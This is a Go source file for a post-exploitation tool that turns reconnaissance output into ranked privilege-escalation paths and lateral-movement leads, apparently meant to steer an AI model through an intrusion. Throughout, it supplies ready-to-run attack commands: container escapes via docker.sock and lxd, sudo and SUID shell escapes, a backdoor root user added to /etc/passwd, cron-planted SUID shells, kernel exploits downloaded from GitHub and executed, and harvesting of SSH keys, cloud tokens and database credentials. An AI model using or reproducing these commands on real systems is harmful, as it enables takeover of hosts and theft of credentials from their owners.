package recon

// 落地后的提权与横向判定层（post-exploit）。与 recon.go 同一条设计原则：
// 纯函数，只解析文本、只做规则判定，不执行命令、不发请求。
//
// 为什么单独做一层而不是让模型读原始输出：`id`/`sudo -l`/`find -perm -4000`/
// `getcap` 这些命令的输出形态随发行版与 locale 差异极大，而提权判断的关键
// 是「哪一条可以直接用」。规则层负责把可用项挑出来并给出配套命令，模型只
// 负责按优先级往下打。
//
// 判据优先级（命中率从高到低）：
//  1. 容器/infra 暴露：docker.sock 可写、lxd 组、特权容器 → 直接 root，最稳；
//  2. sudo 免密/通配 → 直接 root；
//  3. SUID/SGID 与 capabilities → 视具体二进制而定；
//  4. 可写 cron / 服务配置 / PATH 劫持 → 取决于目录权限；
//  5. 内核漏洞 → 最后手段，成功率低且易崩。

import (
	"fmt"
	"regexp"
	"sort"
	"strings"
)

// EscalationPath 是一条提权路径。
type EscalationPath struct {
	ID       string   `json:"id"` // docker_sock / sudo_nopasswd / suid_binary ...
	Title    string   `json:"title"`
	Priority int      `json:"priority"` // 1 最高
	Reliable string   `json:"reliable"` // high | medium | low
	Evidence []string `json:"evidence"` // 命中的原始证据行
	Commands []string `json:"commands"` // 可直接跑的命令
	Note     string   `json:"note,omitempty"`
}

// LateralTarget 是一条横向目标线索。
type LateralTarget struct {
	Target   string   `json:"target"`
	Kind     string   `json:"kind"` // ssh_key | db_cred | token | config | history
	Evidence []string `json:"evidence"`
	Command  string   `json:"command,omitempty"`
}

// EscalateReport 是提权与横向上报的结构化结论。
type EscalateReport struct {
	User        string           `json:"user"`
	OSGuess     string           `json:"os_guess"`
	IsRoot      bool             `json:"is_root"`
	InContainer bool             `json:"in_container"`
	Paths       []EscalationPath `json:"paths"`
	Laterals    []LateralTarget  `json:"laterals"`
	BypassNotes []string         `json:"bypass_notes"`
	NextBest    string           `json:"next_best,omitempty"`
}

// privInput 是调用方收集到的原始文本，全部可选。
type PrivInput struct {
	IDOutput     string `json:"id_output"`     // id / whoami
	UnameOutput  string `json:"uname_output"`  // uname -a
	OSRelease    string `json:"os_release"`    // cat /etc/os-release
	SudoList     string `json:"sudo_list"`     // sudo -l
	SUID         string `json:"suid"`          // find / -perm -4000 2>/dev/null
	Caps         string `json:"caps"`          // getcap -r / 2>/dev/null
	Cron         string `json:"cron"`          // cat /etc/crontab / ls -la /etc/cron*
	WritableDirs string `json:"writable_dirs"` // find / -writable -type d 2>/dev/null 的节选
	Mounts       string `json:"mounts"`        // mount / cat /proc/mounts
	DockerSock   string `json:"docker_sock"`   // ls -la /var/run/docker.sock / docker ps 输出
	EnvOutput    string `json:"env_output"`    // env
	PasswdFile   string `json:"passwd_file"`   // cat /etc/passwd
	SSHKeys      string `json:"ssh_keys"`      // ls -la ~/.ssh 与内容
	HistoryFiles string `json:"history_files"` // cat ~/.bash_history 等
	ConfigFiles  string `json:"config_files"`  // web 配置、.env、数据库配置文件内容
	ShadowRead   string `json:"shadow_read"`   // cat /etc/shadow 是否成功
	TargetKind   string `json:"target_kind"`   // shared_hosting | docker | vm | bastion | unknown
}

var (
	suidInteresting = []string{
		"nmap", "vim", "vi", "find", "bash", "sh", "awk", "perl", "python", "python3",
		"less", "more", "man", "tar", "cp", "mv", "env", "tee", "nano", "ed", "sort",
		"zip", "gdb", "node", "lua", "php", "ruby", "curl", "wget", "nc", "socat",
		"docker", "podman", "mount", "systemctl", "journalctl", "pkexec", "passwd",
	}
	capInteresting = []string{
		"cap_setuid", "cap_setgid", "cap_dac_read_search", "cap_dac_override",
		"cap_sys_admin", "cap_sys_ptrace", "cap_net_raw", "cap_net_admin", "cap_sys_module",
	}
)

// AnalyzePrivilege 把收集到的原始输出变成提权路径清单与横向线索。
func AnalyzePrivilege(in PrivInput) EscalateReport {
	rep := EscalateReport{User: "unknown"}
	idBlob := in.IDOutput
	if idBlob == "" {
		idBlob = in.PasswdFile
	}
	low := strings.ToLower(idBlob)
	// uid=0 即 root；单独一个 "root" 用户名（whoami 输出）也算。
	if strings.Contains(low, "uid=0(") || strings.TrimSpace(low) == "root" {
		rep.IsRoot = true
	}
	if m := regexp.MustCompile(`uid=\d+\(([^)]+)\)`).FindStringSubmatch(idBlob); len(m) == 2 {
		rep.User = m[1]
	} else if m := regexp.MustCompile(`(?m)^([a-z_][a-z0-9_-]{0,31})$`).FindStringSubmatch(strings.TrimSpace(idBlob)); len(m) == 2 {
		rep.User = m[1]
	}

	rep.OSGuess = guessOS(in.UnameOutput, in.OSRelease)
	rep.InContainer = detectContainer(in.Mounts, in.EnvOutput, in.DockerSock)

	if rep.IsRoot {
		rep.NextBest = "已经是 root：跳过提权，直接进入凭据收割与横向（见 laterals）"
	} else {
		rep.Paths = collectPaths(in, rep.InContainer, rep.User)
		sort.SliceStable(rep.Paths, func(i, j int) bool { return rep.Paths[i].Priority < rep.Paths[j].Priority })
		if len(rep.Paths) > 0 {
			rep.NextBest = fmt.Sprintf("优先跑 %s（%s，可靠度 %s）", rep.Paths[0].ID, rep.Paths[0].Title, rep.Paths[0].Reliable)
		} else {
			rep.NextBest = "规则层未命中高置信路径：先补齐命令输出（sudo -l / find -perm -4000 / getcap -r /），按进程与定时任务找写点"
		}
	}

	rep.Laterals = collectLaterals(in)
	rep.BypassNotes = bypassNotes(in, rep.InContainer)
	return rep
}

func collectPaths(in PrivInput, inContainer bool, user string) []EscalationPath {
	var out []EscalationPath

	// 1. docker.sock 可写 / lxd 组：命中即 root，最稳。
	sock := strings.ToLower(in.DockerSock)
	if strings.Contains(sock, "docker.sock") && (strings.Contains(sock, "srw-rw----") || strings.Contains(sock, "srw-rw-rw") || strings.Contains(sock, "root root") || strings.Contains(in.IDOutput, "docker")) {
		out = append(out, EscalationPath{
			ID: "docker_sock", Title: "docker.sock 可访问 → 挂宿主根目录", Priority: 1, Reliable: "high",
			Evidence: []string{"docker.sock 可读/可写或当前用户在 docker 组"},
			Commands: []string{
				`docker -H unix:///var/run/docker.sock ps`,
				`docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt sh`,
			},
			Note: "拿到的是宿主 root；容器内直接 chroot 到 /mnt 即宿主文件系统",
		})
	}
	if strings.Contains(strings.ToLower(in.IDOutput), "lxd") || strings.Contains(strings.ToLower(in.IDOutput), "lxc") {
		out = append(out, EscalationPath{
			ID: "lxd_group", Title: "lxd/lxc 组 → 特权容器挂 /", Priority: 1, Reliable: "high",
			Commands: []string{
				`lxc image import ./alpine.tar.gz --alias privesc 2>/dev/null || lxc image list`,
				`lxc init privesc c1 -c security.privileged=true`,
				`lxc config device add c1 hostroot disk path=/mnt/root source=/`,
				`lxc start c1 && lxc exec c1 -- /bin/sh -c 'chroot /mnt/root /bin/bash'`,
			},
		})
	}

	// 2. sudo 免密 / 通配 / 危险命令
	sudoLines := interestingSudoLines(in.SudoList)
	if len(sudoLines) > 0 {
		cmds := []string{}
		ev := []string{}
		for _, l := range sudoLines {
			ev = append(ev, l)
			bin := sudoBinary(l)
			if spec, ok := sudoEscapes[bin]; ok {
				cmds = append(cmds, spec)
			}
		}
		if len(cmds) == 0 {
			cmds = append(cmds, `sudo -l  # 逐条核对：NOPASSWD + 可写文件/参数注入`)
		}
		out = append(out, EscalationPath{
			ID: "sudo_nopasswd", Title: "sudo 免密或危险命令授予", Priority: 2, Reliable: "high",
			Evidence: ev, Commands: dedupStrings(cmds),
			Note: "通配符授权（如 /usr/bin/*）等价全权；参数可控的二进制按 GTFO 用法直接起 shell",
		})
	}

	// 3. SUID 危险二进制
	if suidHits := scanSUID(in.SUID); len(suidHits) > 0 {
		cmds := []string{}
		ev := []string{}
		for _, h := range suidHits {
			ev = append(ev, h.line)
			if c, ok := suidEscapes[h.bin]; ok {
				cmds = append(cmds, c)
			}
		}
		if len(cmds) == 0 {
			cmds = append(cmds, `# 命中非标准 SUID：用 strings/ltrace 查其调用链，或换 gtfobins 对应条目`)
		}
		out = append(out, EscalationPath{
			ID: "suid_binary", Title: "可利用的 SUID/SGID 二进制", Priority: 3, Reliable: "medium",
			Evidence: ev, Commands: dedupStrings(cmds),
		})
	}

	// 4. capabilities
	if capHits := scanCaps(in.Caps); len(capHits) > 0 {
		out = append(out, EscalationPath{
			ID: "capabilities", Title: "危险 capabilities 授予", Priority: 3, Reliable: "medium",
			Evidence: capHits, Commands: []string{
				`# cap_setuid 的二进制：直接以 root 执行任意命令（语言解释器类最常见）`,
				`./<binary> -c 'import os; os.setuid(0); os.system("/bin/sh")'  # python 系`,
			},
		})
	}

	// 5. 可写 cron / 服务配置
	if strings.Contains(in.Cron, user) || strings.Contains(strings.ToLower(in.Cron), "root") {
		out = append(out, EscalationPath{
			ID: "cron_writable", Title: "可写的 cron 脚本或计划任务目录", Priority: 4, Reliable: "medium",
			Evidence: firstLines(in.Cron, 5),
			Commands: []string{
				`ls -la /etc/cron* /var/spool/cron/crontabs 2>/dev/null`,
				`# 找到 root 执行且当前用户可写的脚本后追加：`,
				`echo 'cp /bin/bash /tmp/rb && chmod 4755 /tmp/rb' >> /path/to/cron_script`,
			},
		})
	}

	// 6. 容器内默认高危配置：挂载了宿主可写目录 = 直接写宿主文件
	if inContainer {
		if hits := hostMountLines(in.Mounts); len(hits) > 0 {
			out = append(out, EscalationPath{
				ID: "container_host_mount", Title: "容器挂载了宿主可写目录", Priority: 1, Reliable: "high",
				Evidence: hits,
				Commands: []string{
					`mount | grep -E 'rw,'`,
					`# 宿主目录可写时：写宿主 crontab 或覆盖宿主可执行文件`,
					`echo '* * * * * root cp /bin/bash /tmp/rb && chmod 4755 /tmp/rb' >> /host/etc/crontab`,
					`cat /proc/1/cgroup  # 确认容器 runtime，再决定逃逸面`,
				},
			})
		}
	}

	// 7. 内核漏洞（最后手段）
	if kv := kernelVersion(in.UnameOutput); kv != "" {
		if exp, ok := kernelExploit(kv); ok {
			out = append(out, EscalationPath{
				ID: "kernel_exploit", Title: "内核版本对应公开提权漏洞", Priority: 6, Reliable: "low",
				Evidence: []string{"uname: " + strings.TrimSpace(in.UnameOutput), "kernel " + kv},
				Commands: []string{exp},
				Note:     "最后手段：内核漏洞常崩机，先在同等环境验证；优先走前 1-4 类",
			})
		}
	}
	return out
}

// find lines of sudo -l worth surfacing
// 真实 sudo -l 行形如：(root) NOPASSWD: /usr/bin/vim
// 分组：m[1]=runas、m[2]=标签或命令（NOPASSWD: / ALL）、m[3]=命令余下部分。
// NOPASSWD 标签落在 m[2]，不在 m[3]——历史上按 m[3] 判会把所有 NOPASSWD 条目全漏掉。
var sudoLineRe = regexp.MustCompile(`(?m)^\s*\(([^)]*)\)\s+(\S+)\s*(.*)$`)

func interestingSudoLines(s string) []string {
	if strings.TrimSpace(s) == "" {
		return nil
	}
	var out []string
	for _, m := range sudoLineRe.FindAllStringSubmatch(s, -1) {
		line := strings.TrimSpace(m[0])
		upperLine := strings.ToUpper(line)
		// 免密（NOPASSWD）或全权（ALL）直接收；否则看二进制是否在 GTFO 表里。
		if strings.Contains(upperLine, "NOPASSWD") {
			out = append(out, line)
			continue
		}
		cmd := strings.TrimSpace(m[2] + " " + m[3])
		if strings.HasPrefix(strings.ToUpper(cmd), "ALL") || strings.HasPrefix(strings.ToUpper(cmd), "SETENV") && strings.Contains(upperLine, "ALL") {
			out = append(out, line)
			continue
		}
		if _, ok := sudoEscapes[sudoBinary(line)]; ok {
			out = append(out, line)
		}
	}
	return out
}

func sudoBinary(line string) string {
	// 去掉 (root) / (ALL:ALL) 之类的 runas 前缀，只留命令部分。
	rest := runasRe.ReplaceAllString(line, "")
	f := strings.Fields(rest)
	if len(f) == 0 {
		return ""
	}
	// 形如 NOPASSWD: /usr/bin/vim —— 命令是第一个含 "/" 的字段。
	for _, tok := range f {
		tok = strings.TrimPrefix(tok, "NOPASSWD:")
		tok = strings.TrimPrefix(tok, "PASSWD:")
		if strings.Contains(tok, "/") {
			return strings.TrimSuffix(tok, "*")
		}
	}
	return ""
}

var runasRe = regexp.MustCompile(`^\s*\([^)]*\)\s*`)

// sudoEscapes 是 sudo 授权后可拿 shell 的常见二进制（GTFO bins 精简）。
var sudoEscapes = map[string]string{
	"/usr/bin/vim": `sudo vim -c ':!/bin/sh'`, "/usr/bin/vi": `sudo vi -c ':!/bin/sh'`,
	"/usr/bin/find":    `sudo find / -exec /bin/sh \; -quit`,
	"/usr/bin/awk":     `sudo awk 'BEGIN{system("/bin/sh")}'`,
	"/usr/bin/perl":    `sudo perl -e 'exec "/bin/sh";'`,
	"/usr/bin/python":  `sudo python -c 'import os; os.system("/bin/sh")'`,
	"/usr/bin/python3": `sudo python3 -c 'import os; os.system("/bin/sh")'`,
	"/bin/bash":        `sudo /bin/bash`, "/bin/sh": `sudo /bin/sh`,
	"/usr/bin/less":      `sudo less /etc/passwd  然后 !/bin/sh`,
	"/usr/bin/man":       `sudo man man  然后 !/bin/sh`,
	"/usr/bin/tar":       `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`,
	"/usr/bin/env":       `sudo env /bin/sh`,
	"/usr/bin/tee":       `echo 'root2::0:0::/root:/bin/sh' | sudo tee -a /etc/passwd`,
	"/usr/bin/nmap":      `sudo nmap --interactive  然后 !sh`,
	"/usr/bin/tcpdump":   `sudo tcpdump -ln -i any -w /dev/null -W1 -G1 -z /tmp/esc.sh`,
	"/usr/bin/systemctl": `sudo systemctl edit --full <unit>  改 ExecStart 为 /bin/sh`,
	"/usr/bin/docker":    `sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh`,
}

var suidEscapes = map[string]string{
	"nmap":    `nmap --interactive  → !sh (旧版)`,
	"vim":     `vim -c ':!/bin/sh'`,
	"vi":      `vi -c ':!/bin/sh'`,
	"find":    `find / -exec /bin/sh -p \; -quit`,
	"bash":    `bash -p`,
	"sh":      `sh -p`,
	"awk":     `awk 'BEGIN{system("/bin/sh")}'`,
	"perl":    `perl -e 'exec "/bin/sh";'`,
	"python":  `python -c 'import os;os.setuid(0);os.system("/bin/sh")'`,
	"python3": `python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'`,
	"less":    `less /etc/passwd  → !/bin/sh`,
	"more":    `more /etc/passwd  → !/bin/sh`,
	"man":     `man man  → !/bin/sh`,
	"tar":     `tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`,
	"cp":      `cp /bin/sh /tmp/s && chmod 4755 /tmp/s && /tmp/s -p`,
	"env":     `env /bin/sh -p`,
	"tee":     `echo pwned | tee /etc/cron.d/pwn`,
}

type suidHit struct{ bin, line string }

func scanSUID(s string) []suidHit {
	var out []suidHit
	for _, line := range strings.Split(s, "\n") {
		line = strings.TrimSpace(line)
		if line == "" || !strings.Contains(line, "-rws") && !strings.Contains(line, "-rwx") {
			continue
		}
		for _, b := range suidInteresting {
			if strings.HasSuffix(line, "/"+b) || strings.Contains(line, "/"+b+" ") {
				out = append(out, suidHit{bin: b, line: line})
				break
			}
		}
	}
	return out
}

func scanCaps(s string) []string {
	var out []string
	for _, line := range strings.Split(s, "\n") {
		l := strings.ToLower(line)
		if strings.TrimSpace(l) == "" {
			continue
		}
		for _, c := range capInteresting {
			if strings.Contains(l, c) {
				out = append(out, strings.TrimSpace(line))
				break
			}
		}
	}
	return out
}

var linuxV = regexp.MustCompile(`(?m)^Linux\s+(\S+)\s+(\d+\.\d+\.\d+)`)

func kernelVersion(uname string) string {
	if m := linuxV.FindStringSubmatch(uname); len(m) == 3 {
		return m[2]
	}
	return ""
}

func kernelExploit(kv string) (string, bool) {
	major, minor, patch := parseKV(kv)
	switch {
	case major == 5 && ((minor == 8) || (minor > 8 && minor < 16) || (minor == 16 && patch <= 11)):
		return `# CVE-2022-0847 DirtyPipe
wget https://raw.githubusercontent.com/Arinerron/CVE-2022-0847-DirtyPipe-Exploit/main/exploit.c -O dp.c && gcc dp.c -o dp && ./dp /usr/bin/su && echo 'pipe:' | su -c 'id'`, true
	case major == 5 && minor >= 4 && minor <= 11:
		return `# CVE-2021-3493 overlayfs (Ubuntu 20.04/20.10)
git clone https://github.com/briskets/CVE-2021-3493 && cd CVE-2021-3493 && gcc exploit.c -o exp && ./exp`, true
	case major == 4 && minor >= 4 && minor <= 19:
		return `# CVE-2021-4034 PwnKit（pkexec；4.x 发行版几乎全有，成功率最高）
wget https://github.com/berdav/CVE-2021-4034/archive/refs/heads/main.zip -O pk.zip && unzip -q pk.zip && cd CVE-2021-4034-main && make && ./cve-2021-4034`, true
	case major == 3 || (major == 4 && minor < 4):
		return `# CVE-2016-5195 DirtyCOW
gcc -pthread dirty.c -o dirty -lcrypt && ./dirty  # 把 root 密码改成 firefart`, true
	}
	return "", false
}

func parseKV(kv string) (int, int, int) {
	p := strings.Split(kv, ".")
	if len(p) < 3 {
		return 0, 0, 0
	}
	var a, b, c int
	fmt.Sscanf(p[0], "%d", &a)
	fmt.Sscanf(p[1], "%d", &b)
	fmt.Sscanf(strings.SplitN(p[2], "-", 2)[0], "%d", &c)
	return a, b, c
}

// rootOnOverlayRe 匹配「根文件系统是 overlay」——容器最可靠的静态特征之一。
// 只认挂在 / 上的 overlay，避免把 Docker 宿主机上其它容器的 overlay 挂载误判。
var rootOnOverlayRe = regexp.MustCompile(`(?m)\son\s+/\s+type\s+overlay\b`)

// hostMountLines 从 mount 输出里挑出「可写 + 挂载点像宿主目录」的行。
// 兼容两种格式：`/dev/sdb1 on /host type ext4 (rw,relatime)` 与
// `/dev/sdb1 on /host rw,relatime`。判据：选项含 rw，挂载点非 /。
func hostMountLines(s string) []string {
	var out []string
	for _, line := range strings.Split(s, "\n") {
		l := strings.TrimSpace(line)
		if l == "" {
			continue
		}
		_, rest, ok := strings.Cut(l, " on ")
		if !ok {
			continue
		}
		mp, opts, _ := strings.Cut(rest, " ")
		if !writableOpts(opts) {
			continue
		}
		if mp == "/" || !hostLikePath(mp) {
			continue
		}
		out = append(out, l)
	}
	return out
}

// writableOpts 判断挂载选项串里是否有 rw（"rw," / "(rw," / 单独 "rw"）。
func writableOpts(opts string) bool {
	for _, f := range strings.Fields(strings.Trim(opts, "()")) {
		if f == "rw" || strings.HasPrefix(f, "rw,") {
			return true
		}
	}
	return strings.Contains(opts, "rw,")
}

func hostLikePath(mp string) bool {
	for _, p := range []string{"/host", "/mnt", "/var/www", "/opt", "/data", "/root", "/etc", "/tmp", "/home", "/srv"} {
		if strings.HasPrefix(mp, p) {
			return true
		}
	}
	return false
}

func detectContainer(mounts, env, sock string) bool {
	blob := strings.ToLower(mounts + "\n" + env + "\n" + sock)
	if rootOnOverlayRe.MatchString(blob) {
		return true
	}
	for _, s := range []string{"/.dockerenv", "docker", "containerd", "kubepods", "lxc", "k8s.io"} {
		if strings.Contains(blob, s) {
			return true
		}
	}
	return false
}

func guessOS(uname, osrelease string) string {
	blob := strings.ToLower(uname + "\n" + osrelease)
	switch {
	case strings.Contains(blob, "ubuntu"):
		return "ubuntu"
	case strings.Contains(blob, "debian"):
		return "debian"
	case strings.Contains(blob, "centos"):
		return "centos"
	case strings.Contains(blob, "red hat") || strings.Contains(blob, "rhel"):
		return "rhel"
	case strings.Contains(blob, "alpine"):
		return "alpine"
	case strings.Contains(blob, "windows"):
		return "windows"
	}
	if strings.Contains(blob, "linux") {
		return "linux"
	}
	return "unknown"
}

func collectLaterals(in PrivInput) []LateralTarget {
	var out []LateralTarget
	// SSH 私钥
	if strings.Contains(in.SSHKeys, "PRIVATE KEY") || strings.Contains(in.SSHKeys, "id_rsa") {
		out = append(out, LateralTarget{
			Target: "ssh_key", Kind: "ssh_key",
			Evidence: firstLines(in.SSHKeys, 3),
			Command:  `cat ~/.ssh/id_rsa  # 拿到后本地 chmod 600 直连同批机器`,
		})
	}
	// 数据库/云凭据（配置与环境里的高频键）
	credRe := regexp.MustCompile(`(?i)(pass(word)?|secret|token|access[_-]?key|api[_-]?key|dsn|mysql://|redis://|postgres://)\s*[:=]\s*\S+`)
	if hits := credRe.FindAllString(in.ConfigFiles, 20); len(hits) > 0 {
		out = append(out, LateralTarget{
			Target: "config_credentials", Kind: "config",
			Evidence: dedupStrings(hits)[:min(6, len(dedupStrings(hits)))],
			Command:  `grep -rEi 'pass|secret|token|key' /var/www /opt /etc/*.conf 2>/dev/null`,
		})
	}
	if strings.Contains(strings.ToLower(in.EnvOutput), "aws_") || strings.Contains(strings.ToLower(in.EnvOutput), "aliyun") {
		out = append(out, LateralTarget{
			Target: "cloud_env", Kind: "token",
			Evidence: []string{"env 中存在云厂商凭据变量"},
			Command:  `env | grep -Ei 'aws|aliyun|tencent|token|key'`,
		})
	}
	// 历史命令里的横向线索
	histRe := regexp.MustCompile(`(?m)^(ssh|scp|mysql|redis-cli|psql|curl).{0,120}$`)
	if hits := histRe.FindAllString(in.HistoryFiles, 12); len(hits) > 0 {
		out = append(out, LateralTarget{
			Target: "history_lateral", Kind: "history",
			Evidence: dedupStrings(hits)[:min(8, len(dedupStrings(hits)))],
			Command:  `cat ~/.bash_history | grep -E 'ssh|scp|mysql|redis-cli|psql'`,
		})
	}
	return out
}

func bypassNotes(in PrivInput, inContainer bool) []string {
	var out []string
	if inContainer {
		out = append(out, "容器内提权往往等价于宿主逃逸：优先看 docker.sock、宿主挂载、CAP_SYS_ADMIN、/proc/1/cgroup")
	}
	if in.TargetKind == "shared_hosting" {
		out = append(out,
			"共享虚拟主机：当前用户是受限 web 用户，SUID 命中率低；优先从同服务器其它站点目录、数据库配置、cron 找横向",
			"共享托管常见路径：/home/*/public_html 其它用户目录、/var/lib/mysql 可读、共享 MySQL 的 FILE 权限跨库读文件")
	}
	if strings.Contains(strings.ToLower(in.Mounts), "noexec") {
		out = append(out, "存在 noexec 挂载：落地二进制要换 /tmp、/dev/shm 或内存执行（memfd）")
	}
	return out
}

func firstLines(s string, n int) []string {
	var out []string
	for _, l := range strings.Split(s, "\n") {
		if strings.TrimSpace(l) == "" {
			continue
		}
		out = append(out, strings.TrimSpace(l))
		if len(out) >= n {
			break
		}
	}
	return out
}
